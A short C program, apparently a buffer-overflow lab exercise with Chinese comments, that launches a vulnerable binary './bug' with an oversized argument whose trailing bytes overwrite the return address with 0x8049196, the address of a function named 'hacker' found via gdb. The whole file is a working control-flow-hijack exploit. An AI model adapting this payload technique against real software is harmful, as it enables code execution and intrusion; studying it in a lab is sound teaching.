#include <stdio.h> 
#include <unistd.h>   /* execve 声明在这里 */

// gdb ./bug
//   print hacker
// 0x8049196

char code[]="0123456789ABCDEFXXXXXXXXXXXX"
"\x96\x91\x04\x08"
"\x00"; 

int main(void) 
{ 
  char *arg[3]; 
  char *envp[1] = {NULL};   /* 声明 envp */
  arg[0]= "./bug"; 
  arg[1]=code; 
  arg[2]=NULL; 
  execve(arg[0], arg, envp);
  
  return 0; 
} 